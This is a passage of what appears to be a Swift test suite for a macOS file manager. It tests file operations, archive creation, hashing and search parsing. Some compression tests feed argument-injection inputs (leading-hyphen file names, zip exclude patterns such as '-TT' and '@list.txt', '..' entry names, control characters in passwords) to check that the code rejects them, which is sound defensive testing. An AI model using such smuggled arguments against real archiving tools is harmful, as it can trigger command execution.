import AppKit
import CoreGraphics
import Foundation
import ImageIO
import Testing
import UniformTypeIdentifiers
@testable import GotooCore
@testable import GotooAI

@Suite("Gotoo Core Tests", .serialized)
struct GotooTests {

    private func makeTempDir() throws -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("gotoo-test-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    // MARK: - 1. DesignTokens & ResolvedTheme

    @Test("All 5 theme presets resolve light and dark cleanly")
    func allThemePresetsResolveLightAndDark() {
        for preset in ThemePreset.allCases {
            for isDark in [false, true] {
                let theme = ResolvedTheme.resolve(preset: preset, isDark: isDark)
                #expect(theme.preset == preset)
                #expect(theme.isDark == isDark)
                #expect(theme.controlHover.alphaComponent > theme.controlBg.alphaComponent)
                #expect(theme.controlPressed.alphaComponent > theme.controlHover.alphaComponent)
                #expect(theme.canvasBackground != theme.sidebarBackground)
            }
        }
    }

    @Test("Density and motion tokens respect ordering")
    func densityAndMotionTokens() {
        #expect(DensityMode.compact.listRowHeight < DensityMode.comfortable.listRowHeight)
        #expect(DensityMode.comfortable.listRowHeight < DensityMode.spacious.listRowHeight)
        #expect(MotionSpeed.off.baseDuration == 0)
        #expect(MotionSpeed.snappy.baseDuration < MotionSpeed.natural.baseDuration)
    }

    // MARK: - 2. FileService: CRUD, Two-Phase Batch Rename, Merge/Flatten, Hashes, Compress/Extract

    @Test("FileService CRUD, conflict policy, and two-phase swap batch rename")
    func fileServiceCRUDAndConflictPolicy() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let folderRes = FileService.createNewFolder(at: dir, name: "Docs")
        guard case .success(let docsDir) = folderRes else {
            Issue.record("createNewFolder failed")
            return
        }
        #expect(FileManager.default.fileExists(atPath: docsDir.path))

        guard case .success(let fileA) = FileService.createNewFile(at: dir, name: "alpha.txt", content: Data("hello".utf8)) else {
            Issue.record("createNewFile failed")
            return
        }

        // 复制冲突 KeepBoth 自动编号
        guard case .success(let copies1) = FileService.copyURLs([fileA], to: docsDir, conflict: .keepBoth),
            case .success(let copies2) = FileService.copyURLs([fileA], to: docsDir, conflict: .keepBoth)
        else {
            Issue.record("copy failed")
            return
        }
        #expect(copies1.first?.to.lastPathComponent == "alpha.txt")
        #expect(copies2.first?.to.lastPathComponent == "alpha 1.txt")

        // Skip 策略
        guard case .success(let skipped) = FileService.copyURLs([fileA], to: docsDir, conflict: .skip) else {
            Issue.record("skip copy failed")
            return
        }
        #expect(skipped.isEmpty)

        // Two-phase swap rename: alpha.txt <-> beta.txt
        guard case .success(let fileB) = FileService.createNewFile(at: dir, name: "beta.txt", content: Data("world".utf8)) else {
            Issue.record("createNewFile B failed")
            return
        }
        let swapRes = FileService.batchRename(mappings: [
            (source: fileA, newName: "beta.txt"),
            (source: fileB, newName: "alpha.txt"),
        ])
        guard case .success(let swapped) = swapRes else {
            Issue.record("two-phase swap rename failed")
            return
        }
        #expect(swapped.count == 2)
        #expect(try String(contentsOf: dir.appendingPathComponent("beta.txt"), encoding: .utf8) == "hello")
        #expect(try String(contentsOf: dir.appendingPathComponent("alpha.txt"), encoding: .utf8) == "world")
    }

    @Test("Merge and flatten folders")
    func mergeAndFlattenFolders() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        guard case .success(let d1) = FileService.createNewFolder(at: dir, name: "F1"),
            case .success(let d2) = FileService.createNewFolder(at: dir, name: "F2"),
            case .success = FileService.createNewFile(at: d1, name: "one.txt", content: Data("1".utf8)),
            case .success = FileService.createNewFile(at: d2, name: "two.txt", content: Data("2".utf8))
        else {
            Issue.record("setup failed")
            return
        }

        let target = dir.appendingPathComponent("Merged")
        let mergeRes = FileService.mergeFolders([FileService.makeEntry(for: d1), FileService.makeEntry(for: d2)], into: target, removeSources: true)
        guard case .success(let mergeResult) = mergeRes else {
            Issue.record("merge failed")
            return
        }
        #expect(mergeResult.moved.count == 2)
        #expect(mergeResult.trashedFolders.count == 2)
        #expect(mergeResult.createdDestination?.standardizedFileURL.path == target.standardizedFileURL.path)
        #expect(FileManager.default.fileExists(atPath: target.appendingPathComponent("one.txt").path))
        #expect(FileManager.default.fileExists(atPath: target.appendingPathComponent("two.txt").path))

        let flatRes = FileService.flattenFolders([FileService.makeEntry(for: target)])
        guard case .success(let flatResult) = flatRes else {
            Issue.record("flatten failed")
            return
        }
        #expect(flatResult.moved.count == 2)
        #expect(flatResult.trashedFolders.count == 1)
        #expect(FileManager.default.fileExists(atPath: dir.appendingPathComponent("one.txt").path))
        #expect(FileManager.default.fileExists(atPath: dir.appendingPathComponent("two.txt").path))
    }

    @Test("Compute MD5, SHA-1, SHA-256, SHA-384, CRC32 vectors and match helper")
    func computeHashesExactVectors() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let file = dir.appendingPathComponent("abc.txt")
        try Data("abc".utf8).write(to: file)

        guard case .success(let h) = FileService.computeHashes(for: file) else {
            Issue.record("computeHashes failed")
            return
        }
        #expect(h.byteCount == 3)
        #expect(h.md5 == "900150983cd24fb0d6963f7d28e17f72")
        #expect(h.sha1 == "a9993e364706816aba3e25717850c26c9cd0d89d")
        #expect(h.sha256 == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        #expect(h.sha384 == "cb00753f45a35e8bb5a03d699ac65007272c32ab0eded1631a8b605a43ff5bed8086072ba1e7cc2358baeca134c825a7")
        #expect(h.crc32 == "352441c2")
        #expect(h.matchingAlgorithm(for: h.sha384.uppercased()) == "SHA-384")
        #expect(h.matchingAlgorithm(for: h.crc32) == "CRC32")
        #expect(h.matchingAlgorithm(for: "deadbeef") == nil)
    }

    @Test("Compress and extract ZIP and TAR.GZ archives")
    func compressAndExtractZipAndTarGz() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        guard case .success(let f1) = FileService.createNewFile(at: dir, name: "note.md", content: Data("# Hi".utf8)),
            case .success(let sub) = FileService.createNewFolder(at: dir, name: "sub"),
            case .success = FileService.createNewFile(at: sub, name: "inner.txt", content: Data("inside".utf8))
        else {
            Issue.record("setup failed")
            return
        }

        let entries = [FileService.makeEntry(for: f1), FileService.makeEntry(for: sub)]
        let zipURL = dir.appendingPathComponent("pack.zip")
        if case .failure(let err) = FileService.compress(entries, to: zipURL, format: .zip) {
            Issue.record("zip failed: \(err.message)")
            return
        }
        #expect(FileManager.default.fileExists(atPath: zipURL.path))

        let outZip = dir.appendingPathComponent("out-zip")
        if case .failure(let err) = FileService.extract(FileService.makeEntry(for: zipURL), to: outZip) {
            Issue.record("unzip failed: \(err.message)")
            return
        }
        #expect(FileManager.default.fileExists(atPath: outZip.appendingPathComponent("note.md").path))
        #expect(FileManager.default.fileExists(atPath: outZip.appendingPathComponent("sub/inner.txt").path))

        let tgzURL = dir.appendingPathComponent("pack.tar.gz")
        if case .failure(let err) = FileService.compress(entries, to: tgzURL, format: .tarGz) {
            Issue.record("tar.gz failed: \(err.message)")
            return
        }
        let outTgz = dir.appendingPathComponent("out-tgz")
        if case .failure(let err) = FileService.extract(FileService.makeEntry(for: tgzURL), to: outTgz) {
            Issue.record("untar failed: \(err.message)")
            return
        }
        #expect(FileManager.default.fileExists(atPath: outTgz.appendingPathComponent("sub/inner.txt").path))
    }

    @Test("Compress safely handles leading-hyphen filenames and rejects invalid entry names or parents")
    func compressHandlesLeadingHyphenFilenamesAndValidatesInputs() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        guard case .success(let flagFile) = FileService.createNewFile(at: dir, name: "-flag.txt", content: Data("flag-data".utf8)),
            case .success(let optFile) = FileService.createNewFile(at: dir, name: "--option", content: Data("option-data".utf8)),
            case .success(let normalFile) = FileService.createNewFile(at: dir, name: "normal.txt", content: Data("normal-data".utf8)),
            case .success(let otherDir) = FileService.createNewFolder(at: dir, name: "other"),
            case .success(let otherFile) = FileService.createNewFile(at: otherDir, name: "elsewhere.txt", content: Data("elsewhere".utf8))
        else {
            Issue.record("setup failed")
            return
        }

        let entries = [
            FileService.makeEntry(for: flagFile),
            FileService.makeEntry(for: optFile),
            FileService.makeEntry(for: normalFile),
        ]

        let zipURL = dir.appendingPathComponent("dash.zip")
        if case .failure(let err) = FileService.compress(entries, to: zipURL, format: .zip) {
            Issue.record("zip with leading-hyphen files failed: \(err.message)")
            return
        }
        let outZip = dir.appendingPathComponent("out-dash-zip")
        if case .failure(let err) = FileService.extract(FileService.makeEntry(for: zipURL), to: outZip) {
            Issue.record("unzip with leading-hyphen files failed: \(err.message)")
            return
        }
        #expect(try String(contentsOf: outZip.appendingPathComponent("-flag.txt"), encoding: .utf8) == "flag-data")
        #expect(try String(contentsOf: outZip.appendingPathComponent("--option"), encoding: .utf8) == "option-data")
        #expect(try String(contentsOf: outZip.appendingPathComponent("normal.txt"), encoding: .utf8) == "normal-data")

        let tgzURL = dir.appendingPathComponent("dash.tar.gz")
        if case .failure(let err) = FileService.compress(entries, to: tgzURL, format: .tarGz) {
            Issue.record("tar.gz with leading-hyphen files failed: \(err.message)")
            return
        }
        let outTgz = dir.appendingPathComponent("out-dash-tgz")
        if case .failure(let err) = FileService.extract(FileService.makeEntry(for: tgzURL), to: outTgz) {
            Issue.record("untar with leading-hyphen files failed: \(err.message)")
            return
        }
        #expect(try String(contentsOf: outTgz.appendingPathComponent("-flag.txt"), encoding: .utf8) == "flag-data")
        #expect(try String(contentsOf: outTgz.appendingPathComponent("--option"), encoding: .utf8) == "option-data")
        #expect(try String(contentsOf: outTgz.appendingPathComponent("normal.txt"), encoding: .utf8) == "normal-data")

        // Invalid entry names must be rejected before invoking Process
        for badName in ["", ".", "..", "sub/file.txt"] {
            let badEntry = FileEntry(url: dir.appendingPathComponent("normal.txt"), name: badName, isDirectory: false)
            if case .success = FileService.compress([badEntry], to: dir.appendingPathComponent("bad.zip"), format: .zip) {
                Issue.record("Expected compress to reject invalid entry name: \(badName)")
            }
        }

        // Items from different local parent directories succeed via staged multi-parent compression
        let mixedEntries = [FileService.makeEntry(for: normalFile), FileService.makeEntry(for: otherFile)]
        let mixedZip = dir.appendingPathComponent("mixed.zip")
        if case .failure(let err) = FileService.compress(mixedEntries, to: mixedZip, format: .zip) {
            Issue.record("Expected multi-parent compression to succeed: \(err.message)")
        } else {
            let outMixed = dir.appendingPathComponent("out-mixed-zip")
            if case .failure(let err) = FileService.extract(FileService.makeEntry(for: mixedZip), to: outMixed) {
                Issue.record("Expected multi-parent zip extraction to succeed: \(err.message)")
            } else {
                #expect(FileManager.default.fileExists(atPath: outMixed.appendingPathComponent("normal.txt").path))
                #expect(FileManager.default.fileExists(atPath: outMixed.appendingPathComponent("elsewhere.txt").path))
            }
        }

        // Non-local remote URLs must still be rejected
        let remoteEntry = FileEntry(url: URL(string: "sftp://example.com/remote.txt")!, name: "remote.txt", isDirectory: false, isRemote: true)
        if case .success = FileService.compress([remoteEntry], to: dir.appendingPathComponent("remote.zip"), format: .zip) {
            Issue.record("Expected compress to reject non-file URLs")
        }

        // Invalid zip exclude patterns must be rejected
        for badPattern in ["@", "@list.txt", "-TT"] {
            if case .success = FileService.compress(
                [FileService.makeEntry(for: normalFile)], to: dir.appendingPathComponent("bad-exclude.zip"), format: .zip, excludePatterns: [badPattern])
            {
                Issue.record("Expected zip compress to reject invalid exclude pattern: \(badPattern)")
            }
        }
    }

    @Test("Encrypted ZIP passes password over PTY without exposing it in process arguments")
    func compressEncryptedZipUsesPTYWithoutExposingPasswordInArgv() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let payload = "top-secret-payload"
        guard case .success(let secretFile) = FileService.createNewFile(at: dir, name: "secret.txt", content: Data(payload.utf8)) else {
            Issue.record("setup failed")
            return
        }

        final class CapturedArgsBox: @unchecked Sendable {
            private let lock = NSLock()
            private var _arguments: [String]?

            var arguments: [String]? {
                lock.withLock { _arguments }
            }

            func set(_ arguments: [String]?) {
                lock.withLock { _arguments = arguments }
            }
        }

        let password = "inert-test-pass!@#"
        let zipURL = dir.appendingPathComponent("encrypted.zip")
        let captured = CapturedArgsBox()

        let result = FileService.compress(
            [FileService.makeEntry(for: secretFile)],
            to: zipURL,
            format: .zip,
            password: password,
            processHandler: { proc in
                captured.set(proc.arguments)
            }
        )

        if case .failure(let err) = result {
            Issue.record("encrypted zip failed: \(err.message)")
            return
        }

        #expect(FileManager.default.fileExists(atPath: zipURL.path))

        let spawnedArgs = try #require(captured.arguments)
        #expect(spawnedArgs.contains("-e"))
        #expect(!spawnedArgs.contains("-P"))
        #expect(!spawnedArgs.contains(where: { $0.contains(password) }))

        // Verify the archive can be decrypted with the expected password
        let unzip = Process()
        unzip.executableURL = URL(fileURLWithPath: "/usr/bin/unzip")
        unzip.arguments = ["-p", "-P", password, zipURL.path, "secret.txt"]
        let outPipe = Pipe()
        let errPipe = Pipe()
        unzip.standardOutput = outPipe
        unzip.standardError = errPipe
        try unzip.run()
        unzip.waitUntilExit()
        let decryptedData = (try? outPipe.fileHandleForReading.readToEnd()) ?? Data()
        #expect(unzip.terminationStatus == 0)
        #expect(String(data: decryptedData, encoding: .utf8) == payload)

        // Verify decryption fails with a wrong password
        let wrongUnzip = Process()
        wrongUnzip.executableURL = URL(fileURLWithPath: "/usr/bin/unzip")
        wrongUnzip.arguments = ["-p", "-P", "wrong-password", zipURL.path, "secret.txt"]
        wrongUnzip.standardOutput = Pipe()
        wrongUnzip.standardError = Pipe()
        try wrongUnzip.run()
        wrongUnzip.waitUntilExit()
        #expect(wrongUnzip.terminationStatus != 0)
    }

    @Test("Encrypted ZIP rejects control characters in password and sanitizes PTY prompt output")
    func compressEncryptedZipRejectsControlCharactersAndSanitizesPrompts() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        guard case .success(let noteFile) = FileService.createNewFile(at: dir, name: "note.txt", content: Data("hello".utf8)) else {
            Issue.record("setup failed")
            return
        }

        final class InvokedBox: @unchecked Sendable {
            private let lock = NSLock()
            private var _invoked = false

            var invoked: Bool {
                lock.withLock { _invoked }
            }

            func mark() {
                lock.withLock { _invoked = true }
            }
        }

        let entry = FileService.makeEntry(for: noteFile)
        for (index, badPassword) in ["line1\nline2", "line1\rline2", "line1\r\nline2", "null\0byte"].enumerated() {
            let zipURL = dir.appendingPathComponent("bad-pass-\(index).zip")
            let invoked = InvokedBox()
            let res = FileService.compress(
                [entry],
                to: zipURL,
                format: .zip,
                password: badPassword,
                processHandler: { _ in invoked.mark() }
            )
            if case .success = res {
                Issue.record("Expected compress to reject invalid ZIP password at index \(index)")
            }
            #expect(!invoked.invoked)
            #expect(!FileManager.default.fileExists(atPath: zipURL.path))
        }

        #expect(FileService.sanitizeZipPTYErrorOutput("Enter password: \r\nVerify password: \r\n") == "")
        #expect(
            FileService.sanitizeZipPTYErrorOutput("Enter password: \r\nVerify password: \r\nzip error: Could not create output file\r\n")
                == "zip error: Could not create output file"
        )
    }

    // MARK: - 3. BatchRenameRule & RenamePresetStore

    @Test("BatchRenameRule templates, regex, and preset store persistence")
    func batchRenameRulesAndPresetPersistence() throws {
        var rule = BatchRenameRule()
        rule.mode = .template
        rule.templateText = "$name_$nnn"
        rule.sequenceStart = 5
        rule.sequenceStep = 2
        #expect(rule.apply(to: "photo.jpg", index: 0) == "photo_005.jpg")
        #expect(rule.apply(to: "photo.jpg", index: 1) == "photo_007.jpg")

        rule.mode = .addReplace
        rule.useRegex = true
        rule.findText = #"^IMG_(\d+)$"#
        rule.replaceText = "Trip_$1"
        #expect(rule.apply(to: "IMG_402.png", index: 0) == "Trip_402.png")

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let presetURL = dir.appendingPathComponent("presets.json")
        #expect(RenamePresetStore.save(name: "旅行照片", rule: rule, to: presetURL))
        let loaded = RenamePresetStore.loadAll(from: presetURL)
        #expect(loaded.count == 1)
        #expect(loaded.first?.rule == rule)
        if let id = loaded.first?.id {
            RenamePresetStore.delete(id: id, from: presetURL)
        }
        #expect(RenamePresetStore.loadAll(from: presetURL).isEmpty)
    }

    // MARK: - 4. SearchQuery Parser & Matcher

    @Test("SearchQuery syntax parsing and matching")
    func searchQuerySyntaxParsingAndMatching() {
        let now = Date()
        let oldDate = now.addingTimeInterval(-60 * 86400)
        let img = FileEntry(
            url: URL(fileURLWithPath: "/tmp/vacation_photo_01.png"),
            isDirectory: false,
            fileSize: 2 * 1024 * 1024,
            modificationDate: now,
            tagNames: ["工作"]
        )
        let thumb = FileEntry(
            url: URL(fileURLWithPath: "/tmp/vacation_thumb.png"),
            isDirectory: false,
            fileSize: 50 * 1024,
            modificationDate: oldDate
        )
        let swiftFile = FileEntry(
            url: URL(fileURLWithPath: "/tmp/AppState.swift"),
            isDirectory: false,
            fileSize: 4096,
            modificationDate: now
        )

        let q1 = SearchQuery(rawQuery: "ext:png -thumb size:>1MB modified:7d tag:工作")
        #expect(q1.matches(img, now: now))
        #expect(!q1.matches(thumb, now: now))
        #expect(!q1.matches(swiftFile, now: now))

        let qOr = SearchQuery(rawQuery: "kind:code OR /photo_\\d+/")
        #expect(qOr.matches(img, now: now))
        #expect(qOr.matches(swiftFile, now: now))
        #expect(!qOr.matches(thumb, now: now))
    }

    @Test("SearchQuery.requiredResourceKeys requests minimal keys per term type")
    func searchQueryRequiredResourceKeysMinimalPerTerm() {
        let baseKeys: Set<URLResourceKey> = [.isDirectoryKey, .isPackageKey]

        // Empty queries prefetch standardResourceKeys to avoid a second lookup for matched items.
        #expect(SearchQuery(rawQuery: "").requiredResourceKeys == FileService.standardResourceKeys)
        #expect(SearchQuery(rawQuery: "   ").requiredResourceKeys == FileService.standardResourceKeys)
        #expect(SearchQuery(rawQuery: "OR").requiredResourceKeys == FileService.standardResourceKeys)

        // Purely name/extension/folder structured queries prefetch only the 2 traversal keys.
        for raw in [
            "ext:swift",
            "-ext:tmp",
            "kind:image",
            "kind:folder",
            "kind:video",
            "kind:audio",
            "kind:document",
            "kind:code",
            "kind:archive",
            "/photo_\\d+/",
            "ext:png -kind:folder /img_\\d+/",
        ] {
            let keys = SearchQuery(rawQuery: raw).requiredResourceKeys
            #expect(keys.count == 2)
            #expect(Set(keys) == baseKeys)
        }

        // .text adds only .localizedTypeDescriptionKey.
        let textKeys = SearchQuery(rawQuery: "文稿").requiredResourceKeys
        #expect(Set(textKeys) == baseKeys.union([.localizedTypeDescriptionKey]))
        #expect(textKeys.count == 3)

        let negTextKeys = SearchQuery(rawQuery: "-thumb").requiredResourceKeys
        #expect(Set(negTextKeys) == baseKeys.union([.localizedTypeDescriptionKey]))

        // .size adds only .fileSizeKey and .totalFileSizeKey.
        let sizeKeys = SearchQuery(rawQuery: "size:>1MB").requiredResourceKeys
        #expect(Set(sizeKeys) == baseKeys.union([.fileSizeKey, .totalFileSizeKey]))
        #expect(sizeKeys.count == 4)

        // .modifiedWithinDays adds only .contentModificationDateKey.
        let modKeys = SearchQuery(rawQuery: "modified:7d").requiredResourceKeys
        #expect(Set(modKeys) == baseKeys.union([.contentModificationDateKey]))
        #expect(modKeys.count == 3)

        // .tag adds only .tagNamesKey.
        let tagKeys = SearchQuery(rawQuery: "tag:工作").requiredResourceKeys
        #expect(Set(tagKeys) == baseKeys.union([.tagNamesKey]))
        #expect(tagKeys.count == 3)

        // Combined query unions only needed keys with no duplicates and excludes unused standard keys.
        let combined = SearchQuery(rawQuery: "ext:png -thumb size:>1MB OR modified:7d tag:工作").requiredResourceKeys
        let expectedCombined: Set<URLResourceKey> = [
            .isDirectoryKey,
            .isPackageKey,
            .localizedTypeDescriptionKey,
            .fileSizeKey,
            .totalFileSizeKey,
            .contentModificationDateKey,
            .tagNamesKey,
        ]
        #expect(Set(combined) == expectedCombined)
        #expect(combined.count == expectedCombined.count)
        #expect(!combined.contains(.isSymbolicLinkKey))
        #expect(!combined.contains(.isHiddenKey))
        #expect(!combined.contains(.creationDateKey))
        #expect(!combined.contains(.addedToDirectoryDateKey))
        #expect(!combined.contains(.isExecutableKey))
        #expect(!combined.contains(.fileAllocatedSizeKey))
        #expect(!combined.contains(.totalFileAllocatedSizeKey))
    }

    private func referenceFullHydrationSearch(
        at root: URL,
        query: SearchQuery,
        showHidden: Bool,
        maxDepth: Int = 5,
        limit: Int = 400
    ) -> [FileEntry] {
        struct DirIdentity: Hashable {
            let dev: dev_t
            let ino: ino_t
        }
        func dirIdentity(for url: URL) -> DirIdentity? {
            var st = stat()
            guard stat(url.path, &st) == 0 else { return nil }
            return DirIdentity(dev: st.st_dev, ino: st.st_ino)
        }

        let fm = FileManager.default
        var results: [FileEntry] = []
        let keys = Set(FileService.standardResourceKeys)
        let searchNow = Date()
        var visitedDirs = Set<DirIdentity>()
        if let rootID = dirIdentity(for: root) {
            visitedDirs.insert(rootID)
        }

        func walk(_ dir: URL, depth: Int) {
            if results.count >= limit { return }
            let options: FileManager.DirectoryEnumerationOptions = showHidden ? [] : [.skipsHiddenFiles]
            guard
                let children = try? fm.contentsOfDirectory(
                    at: dir,
                    includingPropertiesForKeys: FileService.standardResourceKeys,
                    options: options
                )
            else { return }

            var subdirs: [URL] = []
            for item in children {
                if results.count >= limit { return }
                let entry = FileService.makeEntry(for: item, keys: keys)
                if query.matches(entry, now: searchNow) {
                    results.append(entry)
                }
                if entry.isDirectory && !entry.isPackage && !entry.isSymlink && depth < maxDepth {
                    if let id = dirIdentity(for: item) {
                        if visitedDirs.insert(id).inserted {
                            subdirs.append(item)
                        }
                    } else {
                        subdirs.append(item)
                    }
                }
            }
            for sub in subdirs {
                if results.count >= limit { return }
                walk(sub, depth: depth + 1)
            }
        }

        walk(root, depth: 0)
        return results
    }

    @Test("SearchService deferred hydration matches full hydration across all query terms")
    func searchDirectoryDeferredHydrationMatchesFullHydration() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fm = FileManager.default
        let oldDate = Date().addingTimeInterval(-60 * 86400)

        let sub = dir.appendingPathComponent("sub", isDirectory: true)
        let nested = sub.appendingPathComponent("nested", isDirectory: true)
        let hiddenDir = dir.appendingPathComponent(".hidden_dir", isDirectory: true)
        let packageDir = dir.appendingPathComponent("Notes.rtfd", isDirectory: true)
        try fm.createDirectory(at: nested, withIntermediateDirectories: true)
        try fm.createDirectory(at: hiddenDir, withIntermediateDirectories: true)
        try fm.createDirectory(at: packageDir, withIntermediateDirectories: true)

        // Regular files covering all kinds, sizes, dates, tags, hidden, and localizedKind fallbacks.
        let swiftFile = nested.appendingPathComponent("AppModel.swift")
        let imgFile = dir.appendingPathComponent("PHOTO_01.JPG")
        let archiveFile = sub.appendingPathComponent("backup.zip")
        let videoFile = sub.appendingPathComponent("clip.mp4")
        let audioFile = sub.appendingPathComponent("song.mp3")
        let pdfFile = dir.appendingPathComponent("spec.pdf")
        let noExtFile = dir.appendingPathComponent("README")
        let customExtFile = dir.appendingPathComponent("memo.xyz123")
        let hiddenFile = dir.appendingPathComponent(".secret.swift")
        let hiddenNestedFile = hiddenDir.appendingPathComponent("inside.swift")
        let packageInnerFile = packageDir.appendingPathComponent("TXT.rtf")

        try Data("struct AppModel {}".utf8).write(to: swiftFile)
        try Data(repeating: 0xAB, count: 2 * 1024 * 1024).write(to: imgFile)
        try Data(repeating: 0x01, count: 2048).write(to: archiveFile)
        try Data(repeating: 0x02, count: 4096).write(to: videoFile)
        try Data(repeating: 0x03, count: 1024).write(to: audioFile)
        try Data("%PDF-1.4".utf8).write(to: pdfFile)
        try Data("plain text".utf8).write(to: noExtFile)
        try Data("custom".utf8).write(to: customExtFile)
        try Data("hidden".utf8).write(to: hiddenFile)
        try Data("inside hidden".utf8).write(to: hiddenNestedFile)
        try Data("rtf inside package".utf8).write(to: packageInnerFile)

        // Symlink loop back to root.
        let loopLink = sub.appendingPathComponent("loop")
        try fm.createSymbolicLink(at: loopLink, withDestinationURL: dir)

        // Set older modification dates on a subset of files and Finder tags on another subset.
        try fm.setAttributes([.modificationDate: oldDate], ofItemAtPath: archiveFile.path)
        try fm.setAttributes([.modificationDate: oldDate], ofItemAtPath: pdfFile.path)
        try (swiftFile as NSURL).setResourceValue(["工作", "Swift"], forKey: .tagNamesKey)
        try (imgFile as NSURL).setResourceValue(["摄影"], forKey: .tagNamesKey)

        // Verify Candidate localizedKind fallback matches FileEntry when localizedTypeDescription is absent.
        let folderValues = try sub.resourceValues(forKeys: [.isDirectoryKey, .isPackageKey])
        let folderFallback = SearchQuery.Candidate(url: sub, resourceValues: folderValues)
        let docFallback = SearchQuery.Candidate(url: noExtFile, resourceValues: nil)
        let extFallback = SearchQuery.Candidate(url: customExtFile, resourceValues: nil)
        #expect(folderFallback.localizedKind == "文件夹")
        #expect(folderFallback.localizedKind == FileEntry(url: sub, isDirectory: true).localizedKind)
        #expect(docFallback.localizedKind == "文稿")
        #expect(docFallback.localizedKind == FileEntry(url: noExtFile, isDirectory: false).localizedKind)
        #expect(extFallback.localizedKind == "XYZ123 文件")
        #expect(extFallback.localizedKind == FileEntry(url: customExtFile, isDirectory: false).localizedKind)

        let queries = [
            "ext:swift",
            "-ext:swift",
            "kind:folder",
            "kind:image",
            "kind:video",
            "kind:audio",
            "kind:document",
            "kind:code",
            "kind:archive",
            "-kind:folder",
            "/PHOTO_\\d+/",
            "-/PHOTO_\\d+/",
            "size:>1MB",
            "size:<100B",
            "-size:>1MB",
            "modified:7d",
            "-modified:7d",
            "tag:工作",
            "-tag:工作",
            "文稿",
            "文件夹",
            "PDF",
            "XYZ123",
            "-secret",
            "ext:jpg size:>1MB OR kind:archive",
            "ext:swift -secret modified:7d tag:工作",
            "",
        ]

        for showHidden in [false, true] {
            for raw in queries {
                let query = SearchQuery(rawQuery: raw)
                let baseline = referenceFullHydrationSearch(
                    at: dir, query: query, showHidden: showHidden, maxDepth: 5, limit: 400
                )
                let optimized = SearchService.searchDirectoryInternal(
                    at: dir, query: query, showHidden: showHidden, maxDepth: 5, limit: 400
                ) { false }

                #expect(optimized.entries == baseline)
                #expect(optimized.diagnostics.prefetchedKeys == query.requiredResourceKeys)
                #expect(optimized.diagnostics.hydratedEntryCount == optimized.entries.count)
                if !query.isEmpty {
                    #expect(optimized.diagnostics.prefetchedKeys.count < FileService.standardResourceKeys.count)
                }
            }
        }

        // Verify limit cap equivalence.
        let limitQuery = SearchQuery(rawQuery: "-kind:folder")
        let limitedBaseline = referenceFullHydrationSearch(at: dir, query: limitQuery, showHidden: false, limit: 3)
        let limitedOptimized = SearchService.searchDirectoryInternal(at: dir, query: limitQuery, showHidden: false, limit: 3) { false }
        #expect(limitedOptimized.entries == limitedBaseline)
        #expect(limitedOptimized.entries.count == 3)
        #expect(limitedOptimized.diagnostics.hydratedEntryCount == 3)
    }

    @Test("SearchService benchmark on 5,000-file tree verifies minimal prefetch and deferred hydration")
    func searchDirectoryBenchmark5000Files() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fm = FileManager.default
        let oldDate = Date().addingTimeInterval(-60 * 86400)
        let smallPayload = Data(repeating: 0x20, count: 32)
        let largePayload = Data(repeating: 0x41, count: 24 * 1024)

        // Build a 5,000-file tree (depth 4: root -> L1 (5) -> L2 (5) -> L3 (4) = 100 leaf dirs * 50 files = 5,000 files)
        // with exactly 20 files matching ext:swift, size:>10KB, modified:7d, tag:BenchTag, and text "target_match".
        var createdDirs: [URL] = []
        var totalFiles = 0
        var targetCount = 0

        for i in 0..<5 {
            let l1 = dir.appendingPathComponent("d1_\(i)", isDirectory: true)
            createdDirs.append(l1)
            for j in 0..<5 {
                let l2 = l1.appendingPathComponent("d2_\(j)", isDirectory: true)
                createdDirs.append(l2)
                for k in 0..<4 {
                    let l3 = l2.appendingPathComponent("d3_\(k)", isDirectory: true)
                    try fm.createDirectory(at: l3, withIntermediateDirectories: true)
                    createdDirs.append(l3)

                    for f in 0..<50 {
                        let isMatch = (totalFiles % 250 == 0) && targetCount < 20
                        let fileURL: URL
                        if isMatch {
                            fileURL = l3.appendingPathComponent("target_match_\(targetCount).swift")
                            try largePayload.write(to: fileURL)
                            try (fileURL as NSURL).setResourceValue(["BenchTag"], forKey: .tagNamesKey)
                            targetCount += 1
                        } else {
                            fileURL = l3.appendingPathComponent("noise_\(totalFiles).dat")
                            fm.createFile(atPath: fileURL.path, contents: smallPayload)
                            try fm.setAttributes([.modificationDate: oldDate], ofItemAtPath: fileURL.path)
                        }
                        totalFiles += 1
                    }
                }
            }
        }

        // Backdate created directories bottom-up so modified:7d matches only the 20 target files.
        for folder in createdDirs.reversed() {
            try fm.setAttributes([.modificationDate: oldDate], ofItemAtPath: folder.path)
        }

        #expect(totalFiles == 5000)
        #expect(targetCount == 20)

        let benchmarkQueries: [(label: String, raw: String, expectedKeyCount: Int)] = [
            ("ext", "ext:swift", 2),
            ("size", "size:>10KB", 4),
            ("modified", "modified:7d", 3),
            ("tag", "tag:BenchTag", 3),
            ("text", "target_match", 3),
        ]

        for item in benchmarkQueries {
            let query = SearchQuery(rawQuery: item.raw)

            let t0 = CFAbsoluteTimeGetCurrent()
            let baseline = referenceFullHydrationSearch(
                at: dir, query: query, showHidden: false, maxDepth: 5, limit: 400
            )
            let baselineElapsed = CFAbsoluteTimeGetCurrent() - t0

            let t1 = CFAbsoluteTimeGetCurrent()
            let optimized = SearchService.searchDirectoryInternal(
                at: dir, query: query, showHidden: false, maxDepth: 5, limit: 400
            ) { false }
            let optimizedElapsed = CFAbsoluteTimeGetCurrent() - t1

            #expect(optimized.entries == baseline)
            #expect(optimized.entries.count == 20)
            #expect(optimized.diagnostics.prefetchedKeys.count == item.expectedKeyCount)
